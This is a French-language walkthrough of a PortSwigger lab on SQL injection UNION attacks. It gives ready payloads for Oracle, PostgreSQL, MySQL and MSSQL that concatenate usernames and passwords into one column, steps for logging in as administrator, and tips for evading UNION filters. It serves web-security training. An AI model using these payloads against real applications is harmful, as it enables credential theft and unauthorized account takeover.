---
icon: database
---

# Attaque UNION — extraire plusieurs valeurs dans une seule colonne

### SQL injection UNION attack, retrieving multiple values in a single column

{% embed url="https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column" %}

**Objectif :** récupérer `username` et `password` concaténés dans une seule colonne et s’authentifier ensuite en `administrator`.

#### 1) Pré-requis rapides

* Connaître le **nombre de colonnes** retournées par la requête (cf. `ORDER BY` / `UNION NULL` tests).
* Identifier quelle(s) colonne(s) de sortie sont rendues dans la réponse (constantes visibles).

#### 2) Payloads exemples (selon SGBD)

> Adapter le nombre de colonnes (`NULL`/constantes) pour correspondre à la requête vulnérable.

* **Oracle / PostgreSQL (concat par `||`) — requête typique 2 colonnes :**

```sql
' UNION SELECT NULL, username||':'||password FROM users-- -
```

* **MySQL (CONCAT) — 2 colonnes :**

```sql
' UNION SELECT NULL, CONCAT(username, ':', password) FROM users-- -
```

* **MSSQL (CONCAT ou +) — 2 colonnes :**

```sql
' UNION SELECT NULL, CONCAT(username, ':', password) FROM users-- -
```

ou

```sql
' UNION SELECT NULL, username + ':' + password FROM users-- -
```

* **Si la requête originale a 3 colonnes (ex.) :**

{% code overflow="wrap" %}
```sql
' UNION SELECT NULL, NULL, username||':'||password FROM users-- -    -- Oracle/Postgres
```
{% endcode %}

* **Si types incompatibles** (erreur UNION) : forcer conversion / cast :
  * PostgreSQL: `username::text`
  * MySQL: `CAST(username AS CHAR)`
  * Oracle: `TO_CHAR(username)`

#### 3) Procédure concise

1. Détermine `N` colonnes (`ORDER BY 1..N`).
2. Confirme `UNION SELECT` avec `NULL`/constantes.
3. Injecte le payload de concaténation adapté au SGBD et au nombre de colonnes.
4. Repère dans la réponse les lignes `username:password`.
5. Identifie l’entrée `administrator:…` et utilise ces identifiants pour te connecter sur la page d’authentification.

#### 4) Remarques pratiques

* Si les mots de passe sont hachés (ex. bcrypt), l’utilisation directe pour login échouera — il faudra alors utiliser un bypass d’auth si autorisé ou confirmer que les mots de passe sont en clair (fort incident de sécurité).
* Si l’application n’affiche qu’une colonne, concaténation est la bonne approche ; si elle rend plusieurs colonnes, préférer `UNION SELECT username, password` pour clarté.
* Si `UNION` est filtré, tenter variations d’espacement/commentaires ou fonctions (`CONCAT`, `CHR`/`CHAR`) pour contourner les filtres.
